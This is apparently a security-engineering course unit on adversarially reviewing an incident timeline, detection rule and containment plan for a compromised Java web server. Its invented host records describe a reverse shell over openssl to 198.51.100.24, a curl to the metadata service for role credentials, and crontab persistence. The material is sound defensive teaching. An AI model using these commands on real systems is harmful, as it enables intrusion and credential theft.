## Red-Team Your Own Findings

### Advance Organizer

This is the last unit of SecEng 05. In ch09.it05 you ran a full solo rehearsal on a new attack path and produced a timeline, a detection rule and a containment plan.

Those three deliverables are finished, but nobody has yet tried to break them. To **red-team** your own work means to attack it the way a sceptic or an intruder would.

You will use two tools:

- **Scoring rubric for timeline, rule, and plan:** a fixed list of checks, each with a written standard, so you grade the work and not your feeling about it.
- **Adversarial self-review:** a deliberate search for the weakest claim, the cheapest rule bypass and the most dangerous containment step, followed by a revision of each.

> [!question] Entry Prediction  
> A draft contains a complete timeline, a rule that fired on a replay of the attack with 0 false alerts on 500 benign events, and a four-step containment plan. Which conclusion is justified?
>
> (a) The rule will detect this attacker next time.  
> (b) The rule's false positive rate is zero.  
> (c) The rule matches this one recording of the attack.
>
> Commit to one, with a reason, before opening the answer.

> [!check]- Answer & Why  
> **(c).** A replay shows the rule matches the events you gave it. It says nothing about a changed version of the attack, so (a) is unsupported. Zero false alerts in 500 events limits the false positive rate but does not prove it is zero, so (b) is wrong. A completed deliverable is a claim that still has to be tested.

### Concrete-to-Abstract Model

#### The evidence

These records are invented and simplified. All times are UTC on the same day, and it is now 02:55. The host `web-07` runs a Java web application as user ID 998.

**Host records (audit and eBPF sensor)**

| ID | Time | Record |
| --- | --- | --- |
| H1 | 02:14:03 | exec pid 4410, ppid 3102 (`/usr/bin/java`, the web service), auid unset: `bash -c "id; uname -a"` |
| H2 | 02:14:05 | exec pid 4412, ppid 4410: `curl` to `169.254.169.254/.../security-credentials/web-app-role` |
| H3 | 02:14:31 | exec pid 4419, ppid 4410: `openssl s_client -connect 198.51.100.24:443`, piped to `sh -i` (pid 4418), then connect |
| H4 | 02:15:10 | exec pid 4425, ppid 4418: `crontab /tmp/.c`, then a write under `/var/spool/cron` |

`169.254.169.254` is the **instance metadata service**, a local address that hands a virtual machine its role credentials. A **crontab** is a user's list of scheduled commands.

**Cloud API audit records** (all from source IP `198.51.100.24`)

| ID | Time | Record |
| --- | --- | --- |
| C1 | 02:19:41 | `GetCallerIdentity` using `web-app-role` temporary key `ASIA…W1`, session name = web-07's instance ID |
| C2 | 02:21:10 | `AssumeRole` by `…W1` into `ops-automation`, session `nightly-sync`, issues `ASIA…B2` |
| C3 | 02:23:05 | `CreateAccessKey` by `…B2` for user `ci-deploy`, issues long-term key `AKIA…K9` |
| C4 | 02:25:30 | `ListBuckets` by `…B2` |

Object-read logging (data events) was **not enabled**.

**Network record**

N1: `web-07` to `198.51.100.24:443`, opened 02:14:31, no SNI, **48.2 MB out, 0.3 MB in** through 02:54. The sensor writes flow summaries every 10 minutes.

#### The attack as a structure

Solid arrows are directly recorded. Dashed arrows are inferred.

```mermaid
flowchart TD
    X["Request to web app (not in dump)"] -.-> J["java web service"]
    J -->|H1| B["bash"]
    B -->|H2| M["curl to metadata service"]
    B -->|H3| S["shell over TLS (F1)"]
    S -->|H4| CR["crontab entry (F2)"]
    S -->|N1| E["48.2 MB to 198.51.100.24"]
    M -.-> W["web-app-role key used off-host (F3)"]
    W -->|C2| O["ops-automation session (F4)"]
    O -->|C3| K["new ci-deploy key (F5)"]
    O -->|C4| L["bucket list"]
    L -.->|no data events| R["object reads: UNKNOWN"]
```

F1 to F5 are the attacker's **footholds**: everything they could still use.

#### The review loop

```mermaid
flowchart LR
    D["Draft"] --> S["Score each rubric line"]
    S --> A["Attack the lowest line"]
    A --> V["Revise"]
    V --> T["Test or cite evidence"]
    T --> S
```

The invariant: **trust a claim, rule or step only as far as the attempts to break it that it has survived.**

#### The rubric

Score each line 0 (absent or wrong), 1 (partial) or 2 (met and checkable).

| Line | Standard for a score of 2 |
| --- | --- |
| T1 Provenance | Every claim points to raw record IDs |
| T2 Grades | Observed, Inferred and Unknown are correctly separated |
| T3 Gaps | Missing evidence and what it prevents you from saying are stated |
| R1 Behaviour | Rule depends on a required step, not a replaceable value |
| R2 Evasion | Mutations are tested and the residual evasion is stated |
| R3 Volume | False positive bound, daily alerts and triage capacity are shown |
| R4 Streaming | Fields, late events, duplicates and silent failure are handled |
| P1 Coverage | Every foothold is addressed |
| P2 Order | Sequence respects evidence and action dependencies |
| P3 Safety | Each step has verification and rollback (or says it is irreversible) |

The pass mark chosen for this unit is **at least 16 of 20 and no zeros**. The "no zeros" condition stops a strong timeline from hiding a dangerous plan.

For each deliverable, then ask one hostile question:

- **Timeline:** which claim collapses if there is another explanation?
- **Rule:** what is the cheapest change that makes it go quiet?
- **Plan:** after each step, what can the attacker still do?

### Worked -> Faded Practice + Misconception Repair

#### Worked example 1: the weakest timeline claim

**Draft:** "02:14–02:54: the attacker exfiltrated 48 MB of customer data from our storage buckets through web-07."

**Step 1: split the sentence into separate claims.** One sentence can hide a strong claim and an unsupported one.

**Step 2: ask which record supports each.**

| Claim | Grade | Reason |
| --- | --- | --- |
| 48.2 MB left web-07 for that address | Observed (N1) | Directional byte count |
| The bytes were customer data | Unknown | The traffic is encrypted |
| Bucket objects were read | Unknown | No data events |
| Bucket reads passed through web-07 | Unsupported | C4 came straight from the outside address to the cloud API |
| `…W1` was taken through H2 | Inferred | H2 shows the request, not the response; C1 shows later off-host use |

**Step 3: try to disprove the important inference.** A competing hypothesis is that the role credential leaked some other way. The disconfirming query is to search for other reads of the metadata service and other places this session's credential was exposed.

**Step 4: revise.**

> Observed: web-07 sent 48.2 MB to 198.51.100.24 (N1); the content is Unknown. Observed: that address used web-app-role and then ops-automation credentials and created a ci-deploy key (C1–C3). Inferred: the role credential came from H2. Inferred: entry was through the web application (H1). Unknown: the vulnerable request, and whether any bucket object was read.

The **root cause** stays provisional: the application appears to let a request run commands, and the permission for `web-app-role` to assume a role that can create keys widened the damage.

#### Worked example 2: break the rule

**Draft rule:** parent is `/usr/bin/java`, child is `/usr/bin/bash`, and destination IP is `198.51.100.24`.

**Step 1: rank each condition by attacker cost to change.** The IP and the shell name are cheap to replace, so they sit low on the Pyramid of Pain. "Code running under the web service contacts somewhere unusual" is much costlier to avoid.

**Misconception repair: "A blocklist of bad IPs or file hashes gives durable detection."** It catches reuse of known values. A new server or a rebuilt file walks past it. Keep the blocklist as a cheap extra, not as the detection.

**Step 2: rewrite around the required behaviour, then add the persistence path.** A cron job runs under cron, not under the web service. A lineage-only rule would miss it, so the installation itself needs a branch.

```yaml
rule: web_lineage_new_egress          # version-controlled and reviewed
entity: [host, web_service_pid_and_start_time]
match_any:
  - branch: new_egress
    event: process_connect            # arrives at connection start
    ancestor: web.service             # lineage recorded when each process starts
    exclude_main_process: true
    destination_not_in: baseline_30d_of_web_service_children
  - branch: installs_schedule
    event: file_write
    user_id: 998
    path_under: /var/spool/cron
exclude:
  - exe: /usr/local/bin/healthcheck   # BOTH conditions must match
    destination: 10.0.0.5:8080
alert_key: [rule, host, web_service_start, branch]
allowed_lateness: 2m
missing_required_field: dead_letter
```

**Step 3: mutate the attack and replay each version.** These are the expected results from reading the logic. Replays must confirm them.

| Mutation | Draft | Revised |
| --- | --- | --- |
| New attacker IP | Misses | Fires |
| `sh` or Python instead of `bash` | Misses | Fires |
| Scheduled relaunch | Misses | Fires at installation |
| Code runs inside the Java process | Misses | **Misses** |
| Data goes to a destination children already use | Misses | **Misses the egress** |

**Residual evasion statement:** activity wholly inside Java, or through an already-baselined destination without a new crontab, can escape. A separate cloud rule for instance-role credentials used from an unexpected address would cover some credential theft, but not use from the host itself.

#### Put the rule in a stream

- **Late events:** N1 summaries can be 10 minutes old, so the rule uses connect events. Set the watermark using measured pipeline lag; 2 minutes is a starting assumption.
- **Duplicates:** at-least-once delivery can repeat events. The alert key makes repeats update one alert.
- **Silent failure:** if a sensor renames `destination`, the rule could match nothing. Validate the schema, watch field completeness and the dead-letter queue, and send canary events end to end.
- **Source loss:** a heartbeat must alert when `web-07` stops reporting.

#### Count the alerts

Assume 20,000 child-process connections per day across the web fleet, at most 1 of them malicious. The draft tested 500 benign events with zero false alerts. By the rule of three, the approximate 95% upper bound on the false positive rate is

$$
\frac{3}{500} = 0.6\%
$$

That still permits $20{,}000 \times 0.006 = 120$ false alerts per day. With one true alert, precision could be as low as $1/121$, under 1%.

To bound false alerts at about 1 per day, the rate must be at most $1/20{,}000$. With zero false alerts, that needs

$$
n \ge 3 \times 20{,}000 = 60{,}000 \text{ benign events}
$$

These events must be representative and reasonably independent. Real attacks are rarer than one per day, so real precision will be lower. The revised rule is a different rule, so the old 500-event result does not transfer to it.

**Misconception repair: "Ingesting more logs improves the signal."** A new source can add volume, false matches and fields that do not join. It helps when it answers a named question (here, bucket data events answer "were objects read?") and has a common schema, a baseline and a completeness check.

#### Re-score

| Line | Draft | Revised | What is still missing |
| --- | --- | --- | --- |
| T1 | 1 (times only) | 2 |  |
| T2 | 0 | 2 |  |
| T3 | 0 | 2 |  |
| R1 | 1 (lineage only) | 2 |  |
| R2 | 0 | 1 | Mutation replays not yet run |
| R3 | 0 | 1 | Benign replay at scale not yet run |
| R4 | 0 | 1 | End-to-end replay not yet run |

A revision does not earn full marks by being written. It earns them when tested.

#### Faded practice: break the plan

> [!question] Find the most dangerous step  
> **Draft plan**
>
> 1. Terminate web-07.
> 2. Deactivate key `…K9`.
> 3. Revoke `web-app-role` sessions issued before now.
> 4. Patch the application.
>
> Complete this inventory, score P1–P3, name the weakest step, and write a revised order with verification and rollback.
>
| Foothold | Record | Which draft step removes it? |
| --- | --- | --- |
| F1 live shell | H3, N1 | Step 1 |
| F2 crontab entry | H4 | ? |
| F3 web-app-role credential | C1 | ? |
| F4 ? | ? | ? |
| F5 ? | ? | ? |

> [!check]- Answer & Why  
> **Inventory:** F2 goes with step 1. F3 is handled by step 3. F4, the `ops-automation` session from C2, has **no step**. F5, key `…K9` from C3, is handled by step 2.
>
> **Draft score:** P1 = 1 (F4 missed), P2 = 0, P3 = 0.
>
> **Weakest step: step 1.** Termination destroys memory, may delete the disk, and does nothing to credentials already copied elsewhere. Step 2 is also unsafe: while F4 remains active, the attacker may create another key.
>
> **Revised plan**
>
| Order | Action | Verify | Rollback |
| --- | --- | --- | --- |
| 1 | Declare the incident, name a lead, start the decision log; record processes and live connections | Capture is saved and hashed | None needed |
| 2 | Isolate web-07 from the network | N1 stops gaining bytes and new connections fail | Restore saved network rules |
| 3 | In one coordinated cutover: revoke older sessions of **both** roles, deactivate `…K9`, block the role-assumption path | Old credentials are denied; no new sessions or keys appear | Restore policy; reactivate a key only if proven legitimate |
| 4 | Suspend attacker processes, capture memory, snapshot disk | Images exist and hashes match | Resume only inside isolation; captures change nothing that needs undoing |
| 5 | Rebuild from known-good, fix the input flaw, require token-based metadata access, rotate exposed secrets, delete `…K9` | Original attack replay fails | Redeploy the previous good build if the service breaks; deletion is irreversible |
| 6 | Check recovery exit criteria and monitor for re-entry | No foothold or matching behaviour in the agreed period | Return to containment if it recurs |
>
> **Why this order:** recording live connections takes seconds and preserves what isolation would end. Isolation stops the shell while keeping memory. Verify it, because a firewall change may leave an already-open connection running (AWS security groups can do this for tracked connections). Session revocation can also disrupt legitimate workloads using those roles, so estimate and log that impact.
>
> Watching longer is a poor trade here: data is leaving and new access has already been created.

**Misconception repair: "Killing the compromised host immediately is the best first step."** It feels decisive, but it discards volatile evidence and leaves cloud footholds alive. Choose the first action by what it stops, what it destroys and whether it can be undone. Immediate shutdown can still be justified, for example when destructive activity cannot be stopped any other way, and the decision log should say why.

### Exit Check (Production & Transfer)

> [!question] Causal explanation and a new case  
> A Linux build server is compromised. A teammate submits:
>
> - **Timeline:** "The attacker installed a miner through a stolen SSH key." The evidence is a successful key login for user `build` at 03:10 and a new process `/tmp/kworker` at 03:40 under `systemd`, with high CPU use.
> - **Rule:** file hash equals that of `/tmp/kworker`. It passed attack replay, with 0 false alerts on 1,200 benign events. The stream has 8,000 such events per day, and this rule's false-alert budget is 5 per day.
> - **Plan:** "Suspend the miner process." A new systemd unit that restarts it also appears in the file-write records.
>
> 1. Why can this draft be complete and still wrong?
> 2. Name the weakest part of each deliverable and revise it.
> 3. What does the benign test support, and how many zero-false-alert events would meet the budget?

> [!check]- Answer & Why  
> **1.** Completion checks that each section exists. It does not test another explanation, a changed attack or what survives a containment step.
>
> **2. Timeline:** the link between login and miner is Inferred at most. Nothing shown joins their session IDs or lineage, and a `systemd` parent points to a service launch. Revise: "Observed: key login at 03:10 and miner process at 03:40. Unknown: whether they are related, and whether the key was stolen." Then trace who wrote the unit file and binary, using auid, session ID and process records.
>
> **Rule:** changing one byte changes the hash. Target a required behaviour, such as a service account creating a persistent service whose executable is in a temporary directory, then test renamed, rebuilt and relocated versions. State that a binary placed in a normal-looking path could still evade it.
>
> **Plan:** suspension alone leaves persistence and the login path. Record live state, isolate, disable the suspect key and end its sessions, stop the unit from restarting the process, capture memory and disk, then rebuild and rotate secrets the server could read. Verify each action and record how to reverse it.
>
> **3.** The bound is $3/1{,}200 = 0.25\%$, which permits up to about $8{,}000 \times 0.0025 = 20$ false alerts per day. The budget needs a rate of at most $5/8{,}000$, so $n \ge 3 \times 8{,}000 / 5 = 4{,}800$ representative benign events with zero false alerts. A revised rule needs its own test.

### Retention Anchors

**Core primitives**

- Rubric: provenance, grades and gaps; behaviour, evasion, volume and streaming; coverage, order and safety.
- Adversarial self-review: score, attack the weakest part, revise, test.

**Causal edges**

- Merged claims hide unsupported links, so split them and cite each.
- Replaceable values make cheap bypasses, so target required behaviour and state what still evades.
- A small clean test leaves a wide error bound, so compare it with daily volume.
- A missed foothold can undo other containment steps, so ask what the attacker can still do after each one.

**Boundary conditions**

- A passing replay covers only what was replayed.
- A rubric score measures your listed checks. A foothold or data source you never discovered can still be missing, so keep an Unknown list and ask a second reviewer when one is available.
- New evidence can change the grades, the rule and the plan. Record the change in the decision log and review again.
